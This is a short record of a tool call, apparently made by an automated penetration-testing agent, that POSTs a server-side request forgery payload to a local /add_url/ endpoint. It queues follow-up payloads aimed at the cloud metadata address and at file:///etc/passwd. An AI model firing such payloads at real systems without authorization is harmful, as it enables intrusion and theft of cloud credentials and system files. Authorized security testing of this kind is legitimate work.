# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试/add_url/尾斜杠路径POST SSRF载荷

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, timeout 10s","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:5003/","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/add_url/"},"human_readable_thought":"测试/add_url/尾斜杠路径POST SSRF载荷","identifier":"ssrf_trailing_slash_127","next_movements":[{"content":"测试 /add_url/ POST http://127.0.0.1:5003/","id":"ssrf_slash_127","op":"add"},{"content":"测试 /add_url/ POST http://169.254.169.254/latest/meta-data/","id":"ssrf_slash_meta","op":"add"},{"content":"测试 /add_url/ POST file:///etc/passwd","id":"ssrf_slash_file","op":"add"}]}
```

